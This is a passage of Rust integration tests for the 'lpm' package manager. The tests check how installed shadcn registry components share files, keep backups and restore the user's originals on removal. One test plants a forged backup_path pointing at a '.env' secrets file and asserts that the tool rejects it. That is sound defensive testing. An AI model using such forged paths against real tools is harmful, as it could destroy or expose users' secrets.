                json!([{ "path": "ui/x-only.tsx", "type": "registry:ui", "content": "// X\n" }])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "x",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;
    let p_c = phase.clone();
    Mock::given(method("GET"))
        .and(path("/r/c.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let files = if *p_c.lock().unwrap() == 1 {
                json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// D1\n" }])
            } else {
                json!([{ "path": "ui/c-only.tsx", "type": "registry:ui", "content": "// C\n" }])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "c",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/s.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "s",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// D2\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    project.write_file("src/components/ui/shared.tsx", "// D1\n");

    lpm(&project)
        .args([
            "add",
            "@t/x",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args(["add", "@t/c", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            "@t/s",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    *phase.lock().unwrap() = 2;
    lpm(&project)
        .args([
            "add",
            "@t/x",
            "@t/c",
            "@t/s",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    lpm(&project).args(["remove", "@t/s"]).assert().success();

    assert!(
        project.file_exists("src/components/ui/shared.tsx"),
        "removing @t/s must restore user original D1, not delete it"
    );
    assert_eq!(project.read_file("src/components/ui/shared.tsx"), "// D1\n");
}

#[tokio::test]
async fn pre_pass2_handoff_handles_out_of_graph_overwrite_successor_and_elsewhere_backup() {
    let shadcn_server = MockServer::start().await;
    let phase = std::sync::Arc::new(std::sync::Mutex::new(1u8));
    let p_a = phase.clone();
    Mock::given(method("GET"))
        .and(path("/r/a.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let files = if *p_a.lock().unwrap() == 1 {
                json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }])
            } else {
                json!([{ "path": "ui/a-only.tsx", "type": "registry:ui", "content": "// A\n" }])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "a",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/b.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "b",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Y\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/c.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "c",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Z\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/co.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "co",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // Part A: out-of-graph Overwrite successor B must be downgraded when A drops.
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p1)
        .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&p1)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p1)
        .args([
            "add",
            "@t/c",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    *phase.lock().unwrap() = 2;
    lpm(&p1)
        .args([
            "add",
            "@t/a",
            "@t/c",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    for pkg in ["@t/a", "@t/c", "@t/b"] {
        lpm(&p1).args(["remove", pkg]).assert().success();
    }
    assert!(
        !p1.file_exists("src/components/ui/shared.tsx"),
        "shared.tsx must not be resurrected after removing all packages"
    );

    // Part B: teammate checkout missing `.lpm/added-source-backups/` must not fail `add`.
    *phase.lock().unwrap() = 1;
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/shared.tsx", "// user-orig\n");
    lpm(&p2)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2)
        .args(["add", "@t/co", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    std::fs::remove_dir_all(p2.path().join(".lpm/added-source-backups")).unwrap();

    *phase.lock().unwrap() = 2;
    lpm(&p2)
        .args([
            "add",
            "@t/a",
            "@t/co",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
}

#[tokio::test]
async fn overwrite_convergence_self_heal_and_forced_update_never_deadlock_remove() {
    let shadcn_server = MockServer::start().await;
    let a_content = std::sync::Arc::new(std::sync::Mutex::new("// X\n".to_string()));
    let b_content = std::sync::Arc::new(std::sync::Mutex::new("// Y\n".to_string()));
    let ac = a_content.clone();
    Mock::given(method("GET"))
        .and(path("/r/a.json"))
        .respond_with(move |_req: &wiremock::Request| {
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "a",
                "type": "registry:ui",
                "files": [{ "path": "ui/button.tsx", "type": "registry:ui", "content": *ac.lock().unwrap() }]
            }))
        })
        .mount(&shadcn_server)
        .await;
    let bc = b_content.clone();
    Mock::given(method("GET"))
        .and(path("/r/b.json"))
        .respond_with(move |_req: &wiremock::Request| {
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "b",
                "type": "registry:ui",
                "files": [{ "path": "ui/button.tsx", "type": "registry:ui", "content": *bc.lock().unwrap() }]
            }))
        })
        .mount(&shadcn_server)
        .await;

    // 1. Converging Overwrite back to Create owner allows clean deletion in both orders.
    for remove_order in [["@t/a", "@t/b"], ["@t/b", "@t/a"]] {
        *a_content.lock().unwrap() = "// X\n".to_string();
        *b_content.lock().unwrap() = "// Y\n".to_string();
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        lpm(&p)
            .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        lpm(&p)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        *b_content.lock().unwrap() = "// X\n".to_string();
        lpm(&p)
            .args(["add", "@t/b", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        for pkg in remove_order {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert!(
            !p.file_exists("src/components/ui/button.tsx"),
            "converged overwrite must delete button.tsx for order {remove_order:?}"
        );
        assert!(!p.file_exists("lpm-sources.json"));
    }

    // 2. Equal-backup-digest self-heal must not create a deadlocked dual-Overwrite pair.
    *a_content.lock().unwrap() = "// X\n".to_string();
    *b_content.lock().unwrap() = "// Z\n".to_string();
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/button.tsx", "// U\n");
    lpm(&p2)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    p2.write_file("src/components/ui/button.tsx", "// U\n");
    lpm(&p2)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    *a_content.lock().unwrap() = "// Z\n".to_string();
    lpm(&p2)
        .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&p2).args(["remove", "@t/a"]).assert().success();
    lpm(&p2).args(["remove", "@t/b"]).assert().success();
    assert_eq!(p2.read_file("src/components/ui/button.tsx"), "// U\n");
    assert!(!p2.file_exists("lpm-sources.json"));

    // 3. Forced update onto successor's identical bytes must not deadlock remove.
    *a_content.lock().unwrap() = "// X\n".to_string();
    *b_content.lock().unwrap() = "// Z\n".to_string();
    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p3,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p3.write_file("src/components/ui/button.tsx", "// U\n");
    lpm(&p3)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p3)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    *a_content.lock().unwrap() = "// Z\n".to_string();
    lpm(&p3)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p3).args(["remove", "@t/a"]).assert().success();
    lpm(&p3).args(["remove", "@t/b"]).assert().success();
    assert_eq!(p3.read_file("src/components/ui/button.tsx"), "// U\n");
    assert!(!p3.file_exists("lpm-sources.json"));
}

#[tokio::test]
async fn cross_item_transfer_skips_shadowed_owner_and_breaks_repeated_digest_cycles() {
    let shadcn_server = MockServer::start().await;
    let phase = std::sync::Arc::new(std::sync::Mutex::new(1u8));
    let p_a = phase.clone();
    Mock::given(method("GET"))
        .and(path("/r/a.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let files = if *p_a.lock().unwrap() == 1 {
                json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }])
            } else {
                json!([{ "path": "ui/a-only.tsx", "type": "registry:ui", "content": "// A\n" }])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "a",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;
    let p_b = phase.clone();
    Mock::given(method("GET"))
        .and(path("/r/b.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let files = if *p_b.lock().unwrap() == 1 {
                json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Y\n" }])
            } else {
                json!([{ "path": "ui/b-only.tsx", "type": "registry:ui", "content": "// B\n" }])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "b",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;
    let p_c = phase.clone();
    Mock::given(method("GET"))
        .and(path("/r/c.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let files = if *p_c.lock().unwrap() == 1 {
                json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }])
            } else {
                json!([{ "path": "ui/c-only.tsx", "type": "registry:ui", "content": "// C\n" }])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "c",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/new-y.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "new-y",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Y\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/new-z.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "new-z",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Z\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // Part A: A(Create, X) shadowed by out-of-graph B(Overwrite, Y, bak=X);
    // adding A (dropping) + new-y (delivering Y) must co-own with B, not steal A's Create(X).
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p1)
        .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&p1)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    *phase.lock().unwrap() = 2;
    lpm(&p1)
        .args([
            "add",
            "@t/a",
            "@t/new-y",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    for pkg in ["@t/a", "@t/b", "@t/new-y"] {
        lpm(&p1).args(["remove", pkg]).assert().success();
    }
    assert!(
        !p1.file_exists("src/components/ui/shared.tsx"),
        "removing all owners must delete shared.tsx cleanly"
    );

    // Part B: Repeated digest cycle U -> A(X) -> B(Y) -> C(X) handed off to new-z
    // in either CLI argument order must preserve U without stranding backups.
    for order in [
        ["@t/a", "@t/b", "@t/c", "@t/new-z"],
        ["@t/c", "@t/b", "@t/a", "@t/new-z"],
    ] {
        *phase.lock().unwrap() = 1;
        let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p2,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p2.write_file("src/components/ui/shared.tsx", "// U\n");
        for pkg in ["@t/a", "@t/b", "@t/c"] {
            lpm(&p2)
                .args([
                    "add",
                    pkg,
                    "--force",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
        }
        *phase.lock().unwrap() = 2;
        lpm(&p2)
            .args([
                "add",
                order[0],
                order[1],
                order[2],
                order[3],
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        for pkg in ["@t/a", "@t/b", "@t/c", "@t/new-z"] {
            lpm(&p2).args(["remove", pkg]).assert().success();
        }
        assert_eq!(
            p2.read_file("src/components/ui/shared.tsx"),
            "// U\n",
            "user original U must be restored for order {order:?}"
        );
        assert!(!p2.file_exists("lpm-sources.json"));
    }
}

#[tokio::test]
async fn remove_promotes_backup_into_intermediate_self_same_digest_layer_without_deadlock() {
    use sha2::{Digest as _, Sha256};

    let sha_digest = |bytes: &[u8]| format!("sha256-{}", hex::encode(Sha256::digest(bytes)));
    let backup_rel = |pkg: &str, path: &str| {
        let mut hasher = Sha256::new();
        hasher.update(pkg.as_bytes());
        hasher.update([0]);
        hasher.update(path.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(hasher.finalize())
        )
    };

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    project.write_file("src/components/ui/button.tsx", "// Z\n");

    let u_digest = sha_digest(b"// U\n");
    let x_digest = sha_digest(b"// X\n");
    let z_digest = sha_digest(b"// Z\n");

    let bak_a = backup_rel("@t/a", "src/components/ui/button.tsx");
    let bak_b = backup_rel("@t/b", "src/components/ui/button.tsx");
    let bak_c = backup_rel("@t/c", "src/components/ui/button.tsx");
    project.write_file(&bak_a, "// U\n");
    project.write_file(&bak_b, "// X\n");
    project.write_file(&bak_c, "// X\n");

    project.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&json!({
            "schemaVersion": 2,
            "packages": {
                "@t/a": {
                    "version": "1",
                    "files": {
                        "src/components/ui/button.tsx": {
                            "source": "ui/button.tsx",
                            "digest": x_digest,
                            "action": "overwrite",
                            "originalDigest": u_digest
                        }
                    }
                },
                "@t/b": {
                    "version": "1",
                    "files": {
                        "src/components/ui/button.tsx": {
                            "source": "ui/button.tsx",
                            "digest": x_digest,
                            "action": "overwrite",
                            "originalDigest": x_digest
                        }
                    }
                },
                "@t/c": {
                    "version": "1",
                    "files": {
                        "src/components/ui/button.tsx": {
                            "source": "ui/button.tsx",
                            "digest": z_digest,
                            "action": "overwrite",
                            "originalDigest": x_digest
                        }
                    }
                }
            }
        }))
        .unwrap(),
    );

    lpm(&project).args(["remove", "@t/a"]).assert().success();
    lpm(&project).args(["remove", "@t/c"]).assert().success();
    lpm(&project).args(["remove", "@t/b"]).assert().success();

    assert_eq!(project.read_file("src/components/ui/button.tsx"), "// U\n");
    assert!(!project.file_exists("lpm-sources.json"));
}

#[tokio::test]
async fn legacy_forged_backup_path_is_rejected_and_never_deleted_on_downgrade() {
    use sha2::{Digest as _, Sha256};

    let sha_digest = |bytes: &[u8]| format!("sha256-{}", hex::encode(Sha256::digest(bytes)));
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/a.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "a",
            "type": "registry:ui",
            "files": [{ "path": "ui/a-only.tsx", "type": "registry:ui", "content": "// A\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/b.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "b",
            "type": "registry:ui",
            "files": [{ "path": "ui/b-only.tsx", "type": "registry:ui", "content": "// B\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/c.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "c",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Y\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let x_digest = sha_digest(b"// X\n");
    let y_digest = sha_digest(b"// Y\n");

    for args in [
        vec![
            "add",
            "@t/a",
            "@t/c",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ],
        vec![
            "add",
            "@t/a",
            "@t/b",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ],
    ] {
        let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &project,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        project.write_file(".env", "SECRET=keep-me\n");
        project.write_file("src/components/ui/shared.tsx", "// Y\n");
        project.write_file(
            ".lpm/added-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schema_version": 4,
                "packages": {
                    "@t/a": {
                        "version": "1",
                        "source": {
                            "kind": "shadcn",
                            "url": format!("{}/r/a.json", shadcn_server.uri()),
                            "itemDigest": "sha256-a",
                            "itemName": "a"
                        },
                        "files": {
                            "src/components/ui/shared.tsx": {
                                "source": "ui/shared.tsx",
                                "installed_digest": x_digest,
                                "action": "create"
                            }
                        }
                    },
                    "@t/b": {
                        "version": "1",
                        "source": {
                            "kind": "shadcn",
                            "url": format!("{}/r/b.json", shadcn_server.uri()),
                            "itemDigest": "sha256-b",
                            "itemName": "b"
                        },
                        "files": {
                            "src/components/ui/shared.tsx": {
                                "source": "ui/shared.tsx",
                                "installed_digest": y_digest,
                                "action": "overwrite",
                                "backup_path": ".env",
                                "backup_digest": x_digest
                            }
                        }
                    }
                }
            }))
            .unwrap(),
        );

        let out = lpm(&project).args(&args).output().unwrap();
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            !out.status.success(),
            "forged backup_path must fail for {args:?}; stderr={stderr}"
        );
        assert!(
            stderr.to_ascii_lowercase().contains("backup"),
            "forged backup_path must fail with backup validation error for {args:?}; stderr={stderr}"
        );
        assert!(
            project.file_exists(".env"),
            ".env must NEVER be deleted via forged backup_path for {args:?}"
        );
        assert_eq!(project.read_file(".env"), "SECRET=keep-me\n");
    }
}

#[tokio::test]
async fn case_alias_batch_update_reconciles_without_wedging_transaction() {
    let shadcn_server = MockServer::start().await;
    let phase = std::sync::Arc::new(std::sync::Mutex::new(1u8));
    let p_b = phase.clone();
    Mock::given(method("GET"))
        .and(path("/r/b.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let content = if *p_b.lock().unwrap() == 1 {
                "// Y\n"
            } else {
                "// Z\n"
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "b",
                "type": "registry:ui",
                "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": content }]
            }))
        })
        .mount(&shadcn_server)
        .await;
    let p_c = phase.clone();
    Mock::given(method("GET"))
        .and(path("/r/c.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let files = if *p_c.lock().unwrap() == 1 {
                json!([{ "path": "ui/Shared.tsx", "type": "registry:ui", "content": "// Z\n" }])
            } else {
                json!([{ "path": "ui/c-only.tsx", "type": "registry:ui", "content": "// C\n" }])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "c",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&project)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            "@t/c",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    *phase.lock().unwrap() = 2;
    lpm(&project)
        .args([
            "add",
            "@t/b",
            "@t/c",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    lpm(&project).args(["remove", "@t/b"]).assert().success();
    lpm(&project).args(["remove", "@t/c"]).assert().success();
    assert!(!project.file_exists("lpm-sources.json"));
}

#[tokio::test]
async fn repeated_digest_cycles_preserve_user_backup_on_remove_forced_update_and_batch_drop() {
    let shadcn_server = MockServer::start().await;
    let a_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]),
    ));
    let b_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// U\n" }]),
    ));
    let c_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]),
    ));
    let d_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]),
    ));

    let af = a_files.clone();
    Mock::given(method("GET"))
        .and(path("/r/a.json"))
        .respond_with(move |_req: &wiremock::Request| {
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "a",
                "type": "registry:ui",
                "files": *af.lock().unwrap()
            }))
        })
        .mount(&shadcn_server)
        .await;
    let bf = b_files.clone();
    Mock::given(method("GET"))
        .and(path("/r/b.json"))
        .respond_with(move |_req: &wiremock::Request| {
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "b",
                "type": "registry:ui",
                "files": *bf.lock().unwrap()
            }))
        })
        .mount(&shadcn_server)
        .await;
    let cf = c_files.clone();
    Mock::given(method("GET"))
        .and(path("/r/c.json"))
        .respond_with(move |_req: &wiremock::Request| {
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "c",
                "type": "registry:ui",
                "files": *cf.lock().unwrap()
            }))
        })
        .mount(&shadcn_server)
        .await;
    let df = d_files.clone();
    Mock::given(method("GET"))
        .and(path("/r/d.json"))
        .respond_with(move |_req: &wiremock::Request| {
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "d",
                "type": "registry:ui",
                "files": *df.lock().unwrap()
            }))
        })
        .mount(&shadcn_server)
        .await;

    // A. 2-cycle: USER -> a(X, U) -> b(U, X), then remove b, remove a restores U.
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p1.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p1)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p1)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p1).args(["remove", "@t/b"]).assert().success();
    lpm(&p1).args(["remove", "@t/a"]).assert().success();
    assert_eq!(p1.read_file("src/components/ui/shared.tsx"), "// U\n");
    assert!(!p1.file_exists("lpm-sources.json"));

    // B. 3-layer cycle: USER -> a(X, U) -> b(U, X) -> c(X, U), remove a, b, c restores U.
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/shared.tsx", "// U\n");
    for pkg in ["@t/a", "@t/b", "@t/c"] {
        lpm(&p2)
            .args([
                "add",
                pkg,
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
    }
    for pkg in ["@t/a", "@t/b", "@t/c"] {
        lpm(&p2).args(["remove", pkg]).assert().success();
    }
    assert_eq!(p2.read_file("src/components/ui/shared.tsx"), "// U\n");
    assert!(!p2.file_exists("lpm-sources.json"));

    // C. Forced lower-layer update: USER -> a(X) -> b(U), then add a --force (Z) re-links cleanly.
    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p3,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p3.write_file("src/components/ui/shared.tsx", "// ORIG\n");
    lpm(&p3)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p3)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    *a_files.lock().unwrap() =
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Z\n" }]);
    lpm(&p3)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    // Subsequent non-force update of @t/a must apply cleanly (not falsely shadowed).
    *a_files.lock().unwrap() =
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Z2\n" }]);
    lpm(&p3)
        .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert_eq!(p3.read_file("src/components/ui/shared.tsx"), "// Z2\n");
    lpm(&p3).args(["remove", "@t/b"]).assert().success();
    lpm(&p3).args(["remove", "@t/a"]).assert().success();
    assert_eq!(p3.read_file("src/components/ui/shared.tsx"), "// ORIG\n");
    assert!(!p3.file_exists("lpm-sources.json"));

    // D. Repeated-digest co-owner update picks top layer C (not bottom layer A).
    *a_files.lock().unwrap() =
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]);
    *b_files.lock().unwrap() =
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Y\n" }]);
    *c_files.lock().unwrap() =
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]);
    *d_files.lock().unwrap() =
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]);
    let p4 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p4,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p4.write_file("src/components/ui/shared.tsx", "// ORIG\n");
    for pkg in ["@t/a", "@t/b", "@t/c"] {
        lpm(&p4)
            .args([
                "add",
                pkg,
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
    }
    lpm(&p4)
        .args(["add", "@t/d", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    *d_files.lock().unwrap() =
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Z\n" }]);
    lpm(&p4)
        .args(["add", "@t/d", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    for pkg in ["@t/d", "@t/a", "@t/b", "@t/c"] {
        lpm(&p4).args(["remove", pkg]).assert().success();
    }
    assert_eq!(p4.read_file("src/components/ui/shared.tsx"), "// ORIG\n");
    assert!(!p4.file_exists("lpm-sources.json"));

    // E. Batch drop of Create(X) -> Overwrite(Y) -> Overwrite(X) deletes file cleanly.
    let p5 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p5,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p5)
        .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&p5)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p5)
        .args([
            "add",
            "@t/c",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
